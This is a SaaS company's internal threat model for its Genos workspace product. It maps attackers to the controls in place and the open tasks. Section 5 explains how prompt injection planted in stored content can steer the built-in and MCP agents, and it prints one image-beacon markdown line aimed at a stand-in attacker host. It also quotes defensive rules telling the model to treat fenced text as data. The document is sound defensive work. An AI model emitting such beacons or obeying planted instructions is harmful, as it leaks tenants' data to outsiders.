# Threat model

What could go wrong in Genos and what stops it today. Open items are tracked in Genos.
Written for MIP-729 on 2026-11-01, from the code on `main` of each repo and
the docs and Genos tasks cited in each row, for the state of the milestone
MIP-617 (*Data Encryption & Security Hardening*). **Re-checked on 2026-11-29**
(MIP-2634) for what shipped under milestone MIP-2200 up to that day: rows it
changed say so by naming the newer task. Rows it did not touch still describe
2026-11-01. Whether a merged change is deployed was not checked, and production
switches rest on dated task comments. Scores and treatment are in
[`../compliance/RISK_REGISTER.md`](../compliance/RISK_REGISTER.md).

**How to read it.** "Stops it today" names the control: a code module, a doc,
or a MIP task. Task status is as Genos showed it on 2026-11-01. Re-check it
before relying on a row. The **Open** column points to Genos, which holds the
detail of each open item (changed 2026-12-11, when closed items were also brought
up to date). Names only, never values: no secret appears in
this file.

Companion docs: [`ASSET_INVENTORY.md`](ASSET_INVENTORY.md) (what exists),
[`THIRD_PARTY_REVIEW.md`](THIRD_PARTY_REVIEW.md) (what each processor
receives), [`INCIDENT_RESPONSE.md`](INCIDENT_RESPONSE.md) (what to do when it
happens).

---

## 1. The headline

**The Railway project is the layer to protect first.** The goal of the
milestone is that a breach of any single layer cannot become a bulk leak. The
Railway project holds nearly everything:

- Railway disclosed on 2026-10-21 that "an unauthorized third party may have
  accessed encrypted environment variables and, for some of them, obtained the
  decrypted contents", and recommended rolling all of them (quoted in MIP-791).
- Every Railway project member can read every variable
  ([`SECRETS_INVENTORY.md`](SECRETS_INVENTORY.md)). That is by design of the
  console.
- The variables include the session-signing key, `FIELD_ENCRYPTION_KEYS` and
  `BLIND_INDEX_KEYS` (decrypt PII from any dump), `DATABASE_URL`,
  `STRIPE_SECRET_KEY`, and every LLM and vendor key.
- **Closed:** production secrets were rotated on 2026-11-29, and session
  signing moved to RS256 the same day (MIP-2243). Dates are in
  `SECRETS_INVENTORY.md`.

Further work on this layer is an open item, tracked in Genos.

Everything below this section assumes the secrets are intact.

---

## 2. Who attacks, and from where

| Actor | Starts with | Main worry |
| --- | --- | --- |
| Anonymous internet | Nothing | Unauthenticated endpoints, SSRF, credential stuffing, scraping, cost abuse of the demo sign-in |
| Signed-in user in tenant A | A normal account | Reading or changing tenant B's data by id (the IDOR class) |
| Member of a tenant, hostile or compromised | A normal account in the victim tenant | Everything their role can reach, plus **planting content the AI will read** |
| Former member | A stale session, API key or open socket | Access that outlives membership |
| Holder of a leaked API key (`gnos_…`) | One key | Whatever the key's scope and team allow |
| Anyone who can write content the agent reads | A task, note, chat message, title, name, calendar invite | Prompt injection: data exfiltration or writes through the agent or MCP |
| Someone with a console login | Railway, GitHub, Stripe, Resend, a vendor, DNS or the email account | Reads or changes everything behind that console |
| Anyone with the source | `genos-api` and `genos-frontend` are **public** on GitHub; sockets, collab, platform and docs are private | Finds bugs by reading. Nothing in the code may rely on obscurity |

`gh repo list genos-tech` showed that visibility on 2026-11-01.

---

## 3. Tenants

**Model.** A tenant is a team (`TeamMaster`). Projects, channels, note
folders and tasks hang off it. A user can be in several teams. Cross-team
sharing lends one chat, project or note folder to another organisation
([`CROSS_TEAM_SHARING.md`](CROSS_TEAM_SHARING.md)). There is no team
middleware and no team header: `team_id` is a client-supplied parameter, and
every authorisation decision is inline in the view, through the helpers in
`origin/views/utils/scope_guards.py` ([`ACL_AUDIT.md`](ACL_AUDIT.md)).
That is why the controls below are mostly tests and a CI guard.

| What an attacker tries | What stops it today | Open |
| --- | --- | --- |
| Read or change another tenant's data by id | 208-endpoint audit, all rows closed or refuted ([`ACL_AUDIT.md`](ACL_AUDIT.md)). The second audit's holes (task sub-resources, favorites, collab, sockets, existence oracles) are closed (MIP-711 to MIP-715, MIP-838). **CI guard** `origin/tests/test_route_access.py` fails a routed view with no declared access check (MIP-716) | Open item, tracked in Genos (MIP-774, MIP-2278). |
| Escalate through a cross-team share or guest role | Invariants in [`CROSS_TEAM_SHARING.md`](CROSS_TEAM_SHARING.md); membership removal cascades to shared objects (`origin/services/team_membership.py`, `remove_team_member`) | Open item, tracked in Genos (MIP-774). |
| Keep access after being removed | Team keys die with the membership (`revoke_team_api_keys`, MIP-718). The collab server re-asks Django every 60 s per open connection, forwarding the user's token (`genos-collab/access.js`). Search ACLs refresh on membership change (MIP-722). Sockets rooms and presence profiles are server-derived (MIP-715) | **Personal** API keys span every team the owner is in by design; the owner's ACL narrows them. Open item, tracked in Genos. |
| Take over an account | Password reset evicts other sessions and refuses OAuth-only accounts (api #207, [`AUTH_SECURITY_PLAN.md`](AUTH_SECURITY_PLAN.md) §3.1, §3.4). Since 2026-11-14 it also ends every connected AI app and revokes every API key of the member (api #823, `origin/services/credential_revocation.py`; [`MCP_OAUTH.md`](MCP_OAUTH.md) section 6), so a stolen app connection or key does not survive the reset. Profile update can no longer change email or staff fields (MIP-742). Project system users no longer have a guessable password (MIP-743). Sign-in, signup and reset are throttled per IP, and sign-in refuses while Redis is down (MIP-724). Per-account backoff and a spray alert (MIP-2237), password validators at signup and a breached-password check (MIP-2238), opt-in two-step verification (MIP-2239), and the password asked again, with a mail to the owner, before a new key, webhook or AI-app connection (MIP-2240). A human check (Turnstile) on the sign-in, sign-up and reset forms since 2026-12-06 (first switched on 2026-11-29) | Open item, tracked in Genos (MIP-2292). |
| Steal a session | Access token in memory; refresh token in an HttpOnly cookie; CORS is an explicit origin list; HSTS; tokens bound to the password hash (`CHECK_REVOKE_TOKEN`, `apis/settings.py`). Access token 30 minutes by default, renewed ahead of expiry; reusing a rotated refresh token revokes the family; open sockets are closed when a login ends (MIP-2241, MIP-2242) | Open item, tracked in Genos (MIP-766). |
| Run script in a victim's browser (XSS) | Strict CSP on the frontend (`frame-ancestors 'none'`, `object-src 'none'`, `form-action 'self'`; checked in MIP-774's passive pass). CodeQL on genos-api and genos-frontend. A live `javascript:` task link was fixed (MIP-821). SVG emoji are served as attachments (`origin/views/common/media_views.py`) | Open items, tracked in Genos (MIP-734, MIP-822). |
| Upload something hostile | Type allowlist and content sniffing on every upload (MIP-726). Absolute 95 MiB ceiling plus per-tier limits (`origin/views/utils/upload_limits.py`). Image metadata stripped (MIP-2234) | Open item, tracked in Genos. |
| Make the server fetch an internal URL (SSRF) | The unauthenticated page-title fetch was fixed (MIP-717). Outbound webhook URLs are checked and resolved once before the request (`origin/services/outbound_url.py`, `webhook_delivery.py`, MIP-819) | The GIF proxy and the GitHub and Google calls go to fixed hosts. No other user-supplied fetch was found in `requests.`/`httpx.` calls on 2026-11-01; re-grep after adding a feature |
| Abuse volume (scraping, cost) | Per-user, per-IP and per-feature throttles (`THROTTLE_*` in [`RAILWAY_DEPLOY.md`](RAILWAY_DEPLOY.md) §4.6.7, MIP-724); caps on bulk reads (MIP-724); AI credit engine and `AI_AGENT_KILL_SWITCH` | The anonymous demo sign-in (`DemoSignInView`) creates a user and seeded data; it has its own throttle and a daily cleanup cron. Open item, tracked in Genos. |
| Mass sign-in or enumeration via email | Email is looked up through a blind index; signup, sign-in and reset do not say whether an address exists (MIP-2232); reset always answers 200; `email_not_verified` is shown only after a correct password (`AUTH_SECURITY_PLAN.md` §2.2) | Residual risk accepted (MIP-769); detail in Genos. |

---

## 4. Data stores

All four stores sit on Railway's private network (`*.railway.internal`).
Production runs only on Railway. GCP is paused as of 2026-11-01 and is
mentioned only in §9.

### 4.1 Postgres

Holds everything durable, including every collaborative document
(`yjs_documents`) ([`BACKUP_RESTORE.md`](BACKUP_RESTORE.md) §1).

| What an attacker tries | What stops it today | Open |
| --- | --- | --- |
| Reach it from the internet | Public TCP proxy **deleted** 2026-11-01 (closeout state table). Services use the private URL | None known. Re-check after any `railway connect` use ([`BACKUP_RESTORE.md`](BACKUP_RESTORE.md) §5) |
| Sniff or downgrade the connection | The api forces `sslmode=require`; the server has `ssl=on`, TLS 1.2 minimum (checked 2026-11-01); collab defaults to `PG_SSLMODE=require` ([`RAILWAY_DEPLOY.md`](RAILWAY_DEPLOY.md) §3.1) | None known |
| Read a dump or a stolen volume | PII columns are Fernet-encrypted: user email, location, bio, and the connected-account, team, invite and suppressed-address emails (MIP-619). OAuth tokens, webhook signing secrets and push keys too (MIP-618). Email lookup goes through an HMAC blind index. Audit-log labels are masked (MIP-765). API keys are SHA-256 hashes. Railway states AES-256 at rest for volumes and backups (recorded 2026-11-24) | Residual risk accepted; detail in Genos. Open items, tracked in Genos (MIP-623, MIP-2284). |
| Decrypt the PII after getting a dump | Keys live in Railway variables, not in the database | Open item, tracked in Genos (MIP-773). |
| Lose or destroy the data | Railway volume backups, daily and weekly (MIP-1976); restore procedure rehearsed 2026-10-19 on a copy of the dev database, and a timed restore drill passed 2026-12-11 (MIP-2248; [`BACKUP_RESTORE.md`](BACKUP_RESTORE.md) §6) | Open item, tracked in Genos (MIP-773). |
| Keep data forever | Approved retention periods and purge crons running since 2026-11-28 (MIP-2251, MIP-2252); account deletion cancels billing, then anonymises (`origin/services/account_deletion.py`); an erasure log is replayed after a restore (MIP-2249) | Open items, tracked in Genos (MIP-2281, MIP-812). |
| Tamper with the audit trail | `SecurityEvent` is append-only (`AppendOnlyError`); kept 365 days by default (`SECURITY_EVENT_RETENTION_DAYS`). Production records that a command, shell or inline script ran (MIP-2260, §7); `operator_cutoff` (MIP-865) writes fuller rows | Residual risk accepted for what the operator audit does not record; detail in Genos. |

### 4.2 Redis

Read caches (up to 1 h), throttle counters (2 days), presence
([`BACKUP_RESTORE.md`](BACKUP_RESTORE.md) §1).

| What an attacker tries | What stops it today | Open |
| --- | --- | --- |
| Reach it, or read cached API responses | Proxy deleted 2026-11-01; `REDIS_URL` on backend-django is the private reference; the api refuses a plain `redis://` URL to a public host (MIP-621) | Caches can hold copies of tenant data for up to an hour. Open item, tracked in Genos. |
| Take Redis down to switch throttles off | Sign-in **refuses** while Redis is down (MIP-724). The public-API and MCP rate limits count in the process instead (MIP-2266) | Open item, tracked in Genos. |

### 4.3 OpenSearch

The search index and the agent's retrieval store. Derived from Postgres.
It holds searchable tenant content, by design (MIP-617 *Risks*).

| What an attacker tries | What stops it today | Open |
| --- | --- | --- |
| Reach it from the internet, or without a login | Auth and TLS required, no public domain, the node refuses to boot with one (MIP-721; [`RAILWAY_DEPLOY.md`](RAILWAY_DEPLOY.md) §4.4). MIP-774 found no HTTP answer on port 9200 from outside. `ops-alert-tick` mails 30 days before the TLS CA or node certificate expires | Open item, tracked in Genos. |
| Use the app login to read another tenant's content | Tenant and ACL scoping is done in the **query** the api builds, not by separate indices. Stale ACLs after a member leaves were fixed (MIP-722); deleted data is purged by hooks, tombstones and a sweep ([`../search/OPENSEARCH_SYSTEM_OVERVIEW.md`](../search/OPENSEARCH_SYSTEM_OVERVIEW.md)) | Residual risk accepted; detail in Genos. |

### 4.4 Media volume

User uploads on `backend-django-volume` at `DJANGO_MEDIA_ROOT`.

| What an attacker tries | What stops it today | Open |
| --- | --- | --- |
| Fetch a file by guessing its path | `/media/` resolves each path to its owning object and checks that object's ACL (task, chat, note); an unmapped prefix is denied and logged. Only the avatar and emoji prefixes are public (`origin/views/common/media_views.py`) | Avatars are public by design: they are the Web Push icons |
| Upload active content | MIP-726 allowlist and sniffing; SVG emoji are safe only because they are served as attachments | Open item, tracked in Genos. |
| Lose the files | Copy procedure in [`BACKUP_RESTORE.md`](BACKUP_RESTORE.md) §3; daily and weekly volume backups (confirmed 2026-12-06); uploads copy restored and checked in the 2026-12-11 drill | Open item, tracked in Genos (MIP-773). |

### 4.5 Smaller stores

| Store | Note |
| --- | --- |
| Railway logs | Redaction of secrets and emails in log lines (`apis/log_redaction`, MIP-622). Open items, tracked in Genos (MIP-2296, MIP-2645). |
| Browser storage | The team cache in IndexedDB is wiped on sign-out (MIP-809). Phone numbers are not collected (MIP-2464), and the client strips any that an earlier build cached (MIP-768). Access token is in memory only |
| Local laptops and agent sessions | The operator's machine holds the `railway` and `gh` CLI logins and a Genos MCP key, and AI coding agents run with those logins. Open item, tracked in Genos. |

---

## 5. The AI agent and the MCP surface

**What exists.** Genos's own agent (Spotlight) reads the workspace with
tools and can propose writes, which pause on an approval card. The MCP server
(`/api/public/v1/mcp`) publishes the same tools to an outside agent (Claude
Code and similar) with an API key. On MCP the
key's `write` scope is the consent ([`MCP_SERVER.md`](MCP_SERVER.md) §3.3).
The public REST API and outbound webhooks are the other machine surfaces
([`PUBLIC_API.md`](PUBLIC_API.md)).

**The structural risk.** Anyone who can write text that an agent later reads
holds that agent's authority. No credentials are needed, only the ability to
write a task, note, chat message, title, name or calendar invite in a place
the victim's agent will retrieve.

| Path | What stops it today | Open |
| --- | --- | --- |
| **Injected instruction in stored content** steers the agent | Workspace text is fenced in `<workspace_content>` and the prompt says fenced text is data (`origin/search_engine/agent/model_fence.py`; titles and project names MIP-735, sprint/folder names, usernames and calendar summaries MIP-801). Web results are fenced as `<web_content>`. Every MCP read starts with an "[Untrusted content…]" notice and `_meta: {"genos/untrustedContent": true}`. Planted-instruction evals were run on 2026-11-24 (MIP-2264) | Open items, tracked in Genos (MIP-2295, MIP-2303). |
| **Zero-click image beacon**: the model emits `![](https://attacker/?d=…)` and the browser fetches it | No renderer of model output produces an `<img>`; an image shows as a chip naming its host. All seven renderers are covered, and a source-scan test stops a new one skipping it (MIP-723) | Open item, tracked in Genos (MIP-734). |
| **Exfiltration through links** | External links show "(host)" and carry `noreferrer`, in chat and in the note editor (MIP-723, MIP-737) | Open item, tracked in Genos. |
| **Exfiltration through `search_web`**: the query goes to Tavily verbatim | `origin/search_engine/agent/egress.py` refuses a query that repeats a long word run from retrieved text, or an email, URL or long id the user did not type. Prompt rule 5 forbids copied text in queries (MIP-723) | Open item, tracked in Genos. |
| **Injected write through the in-app agent** (phishing link in a note, wrong assignee) | Writes pause on an approval card; the card shows the host of links (MIP-723); labels on the card are resolved only for objects the caller may read (MIP-842). Some approved writes can be undone for 7 days (MIP-889, [`AGENT_APPROVAL_EDIT_UNDO.md`](../spotlight/AGENT_APPROVAL_EDIT_UNDO.md)); the card says which cannot | Open item, tracked in Genos. |
| **Injected write over MCP**: a coding agent reads a hostile task and then calls a write tool | A **read** key cannot write. A write key can only do what its owner can do in the UI (same `scope_guards`). `delete_calendar_event` needs a per-key `allow_destructive`, off by default (MIP-723). Task description rewrites keep the old body and the app can restore it (MIP-738, MIP-820). Writes appear in the task activity feed | Open item, tracked in Genos. |
| **Cross-tenant read through a tool** | Each tool checks the key user's ACL with `scope_guards`; the agent's `team_id` is server-verified (api #260); there is no second ACL path ([`MCP_SERVER.md`](MCP_SERVER.md) §3.6) | Covered by tests. Open item, tracked in Genos (MIP-774). |
| **Leaked API key** | Only the SHA-256 hash is stored; default expiry 90 days, maximum 365; a key authenticates under `/api/public/` and nowhere else; a team key works only while its owner is a team member; revoked or expired keys are refused on the next request; a deactivated or deleted owner kills the key (MIP-718; [`PUBLIC_API.md`](PUBLIC_API.md) §2). Keys cannot mint keys. Plan limits on calls, keys and connections are enforced (recorded 2026-11-24, MIP-2266); unusual read volume alerts the operator (MIP-2636); automatic pausing enforces since 2026-12-06 (MIP-2259) | Open items, tracked in Genos (MIP-2640, MIP-2652). Log-only alerts: residual risk accepted (2026-12-11); detail in Genos. |
| **Spend / denial of wallet** | `THROTTLE_AGENT` (30/min), the credit ledger, `AGENT_DISABLED_TOOLS` and `AI_AGENT_KILL_SWITCH` (refuses new asks; `apis/settings.py`) | The kill switch needs a settings change and redeploy; in-flight runs finish |
| **Content leaves through channels the user set up**: webhooks, email, push | Webhook URLs are validated (SSRF rules); signing secrets are encrypted; email honours the bounce and complaint suppression list | A webhook endpoint a tenant owner sets receives chat and task payloads by design ([`PUBLIC_API.md`](PUBLIC_API.md) §5); webhook creation is logged (`webhook.created`). Open item, tracked in Genos. |
| **A harmful public skill** (Genos Skills) makes members' agents send data out | A publish scan in several languages, including scheme-less addresses (MIP-2642); each skill's first public version from a non-official author waits for the operator even when the scan passes (MIP-2665); holds, reports and auto-hides alert the operator (MIP-2643); people who installed or ran a skill taken down as harmful are told (MIP-2644); a copy keeps its outside origin and is confirmed before it runs (MIP-2646); `GENOS_SKILLS_PUBLIC=false` | Open items, tracked in Genos (MIP-2647, MIP-2654). |
| **Provider-side**: what the LLM, embedding and rerank vendors keep | Business-tier APIs; see [`THIRD_PARTY_REVIEW.md`](THIRD_PARTY_REVIEW.md) | Open item, tracked in Genos (MIP-2246). |

---

## 6. Third-party processors

Detail, data flows and the keep-or-drop view are in
[`THIRD_PARTY_REVIEW.md`](THIRD_PARTY_REVIEW.md). The threat-model view:

| Attacker's move | What stops it today | Open |
| --- | --- | --- |
| Take over a vendor account or key and read what Genos sent | Keys live in Railway variables, each listed in [`SECRETS_INVENTORY.md`](SECRETS_INVENTORY.md); vendor keys rotated 2026-11-29 | Open item, tracked in Genos (MIP-771). |
| Use a leaked key to run up cost or read the vendor-side log | Revocation at the vendor | Open item, tracked in Genos. |
| Send a vendor more than it needs | Only the content needed per request goes to LLMs; PostHog loads only after the visitor accepts | The embedder receives **every indexed chunk**, the largest content flow. Open item, tracked in Genos. |
| A vendor is breached | Not in Genos's control | [`INCIDENT_RESPONSE.md`](INCIDENT_RESPONSE.md) §3 and §4 apply. Open item, tracked in Genos. |

---

## 7. Operator and admin consoles

Consoles that can reach production: the email account behind them, Railway,
GitHub (`genos-tech`), Cloudflare (DNS and proxy), the `genosai.dev` registrar, Stripe,
Resend, each LLM and search vendor, PostHog, GIPHY, WarpStream. Full list in
[`ASSET_INVENTORY.md`](ASSET_INVENTORY.md).

| What an attacker tries | What stops it today | Open |
| --- | --- | --- |
| Phish or reset one console password | MIP-771 asks for MFA on every console and recovery codes offline. Status per console is kept in Genos | Open items, tracked in Genos (MIP-2645, MIP-2280). |
| Use Railway to read or change anything | Railway revoked all its access tokens itself after the incident (MIP-791 comment); CI holds one Railway token, for the daily drift check: a secret of a genos-platform environment that only `main` may use ([`SECRETS_INVENTORY.md`](SECRETS_INVENTORY.md)) | Open item, tracked in Genos. |
| Merge a malicious change | Blocking `gitleaks` scan on every repo; `pip-audit` and `npm audit` blocking (MIP-750, MIP-751); Dependabot (MIP-753); CodeQL on api and frontend. The `genos-branch-rule` ruleset is **active** on every code and docs repo and requires `gitleaks` everywhere and the test job on every repo with app code ([`ASSET_INVENTORY.md`](ASSET_INVENTORY.md) §4). genos-frontend's `uptime` workflow logs are public | Open items, tracked in Genos (MIP-2271, MIP-753). |
| Use the Django admin | **Disabled** in `apis/urls.py` (`admin/` is commented out; MIP-774 confirmed a 404) | Every operator action is therefore a `railway ssh` command. `manage.py` commands, `shell`, and `python -c` / piped / script runs that load Django are recorded as `ops.command` or `ops.shell_opened`/`closed` security events with redacted arguments, and anything off the allowlist also emails an alert ([`ALERTS.md`](ALERTS.md), MIP-2260). Residual risk accepted for the rest; detail in Genos |
| Find old secrets in git history | Literals removed from the tree (MIP-720); `.gitleaksignore` entries only after revocation | Closed: the old WarpStream keys and old `gnos_` keys were revoked on 2026-11-29 (MIP-733). |
| Operator laptop or an agent session is compromised | Production actions need Ken's go-ahead; the MCP key is scoped to the owner's ACL | Open item, tracked in Genos. |
| One person, one point of failure | The team is effectively one operator ([`INCIDENT_RESPONSE.md`](INCIDENT_RESPONSE.md) §1). A break-glass procedure is written ([`../compliance/BUSINESS_CONTINUITY.md`](../compliance/BUSINESS_CONTINUITY.md)) | Residual risk accepted (2026-11-24, MIP-2280); detail in Genos. |

---

## 8. Edge, real-time services and availability

| Topic | State | Open |
| --- | --- | --- |
| TLS | TLS 1.0 and 1.1 refused, 1.2 and 1.3 accepted on all four public hosts (closeout, 2026-11-01; apex, api and sockets re-checked 2026-12-11). HSTS `max-age=31536000; includeSubDomains`, no `preload`; CAA records since 2027-01-02 ([`EDGE_TLS_POLICY.md`](EDGE_TLS_POLICY.md)) | Certificates are monitored by the `uptime` workflow |
| Cloudflare proxy / WAF | On since 2026-12-11 (free plan, MIP-2235 D3) for the apex and api, and since 2026-12-25 for the chat host: TLS mode Full, minimum TLS 1.2, two custom rules and one sign-in rate limiting rule; the api takes the real client address through `RealClientIPMiddleware` and, since 2026-12-14, requires the header Cloudflare adds; the chat server takes the visitor's address by the same rule. [`CLOUDFLARE_EDGE_RUNBOOK.md`](CLOUDFLARE_EDGE_RUNBOOK.md) | Further edge items, tracked in Genos. |
| Sockets (`genos-sockets`) | Never verifies a token itself; forwards the client's bearer to the api for every event; refuses to boot with a wildcard CORS entry | Open item, tracked in Genos (MIP-856). |
| Collab (`genos-collab`) | Verifies the JWT, then asks the api per document; fails closed; viewers read-only; re-check every 60 s; internal body push signed with its own `COLLAB_INTERNAL_SECRET` (MIP-621, MIP-714) | Closed 2026-11-29: session signing moved to RS256 (MIP-2243). |
| Fail-closed config | A missing secret stops a service booting (`RAILWAY_DEPLOY.md` §3.1, MIP-719); `DJANGO_DEBUG` is off unless exactly `true` | Optional features that are unset are skipped silently by design |
| Availability and recovery | Alerts by email (`ops-alert-tick`), a sound rule on the operator's phone for them (tested 2026-12-11), the outside `uptime` probe ([`ALERTS.md`](ALERTS.md)), rollback by redeploy ([`ROLLBACK.md`](ROLLBACK.md)) | Open items, tracked in Genos (MIP-2296, MIP-2641). See [`INCIDENT_RESPONSE.md`](INCIDENT_RESPONSE.md) §6 |
| Domain | `genosai.dev` registered 2026-05-20 at Cloudflare Registrar, expires 2027-05-20; the probe alerts 30 days before | Open item, tracked in Genos. |

---

## 9. A note on GCP

GCP is paused as of 2026-11-01 and is not production. Two things still touch
it, so it is not irrelevant to this model: the Vertex service account that
`GEMINI_SA_BASE64` authenticates as, if production's LLM or embedder uses
Vertex (it does: [`SUBPROCESSORS.md`](SUBPROCESSORS.md) section 2), and the AI-cost-report
bucket the three `ai-cost-dashboard-*` crons upload to
([`ENVIRONMENTS.md`](ENVIRONMENTS.md)). Left-over key clean-up is an open item,
tracked in Genos (MIP-733).

---

## 10. Open items at a glance

Open items are tracked in Genos, not listed here: MIP-623, MIP-734, MIP-766,
MIP-771, MIP-773, MIP-774, MIP-791, MIP-812, MIP-856, MIP-2235, MIP-2246,
MIP-2260, MIP-2271, MIP-2272, MIP-2278, MIP-2280, MIP-2281, MIP-2284,
MIP-2292, MIP-2296, MIP-2641, MIP-2645.

Closed since the first version: secret rotation (2026-11-29), RS256 session
signing (2026-11-29, MIP-2243), revocation of old keys (2026-11-29, MIP-733),
the human check on forms (2026-12-06), automatic pausing (2026-12-06), a timed
restore drill (2026-12-11, MIP-2248).

---

## 11. Not modelled

SSO, passkeys (on in production since 2026-12-07, see
[`AUTH_SECURITY_PLAN.md`](AUTH_SECURITY_PLAN.md) §4.8), BYOK implementation, and
client-side end-to-end encryption are not modelled. The GCP
Terraform environment and the Cloud Run deploy path are not production.
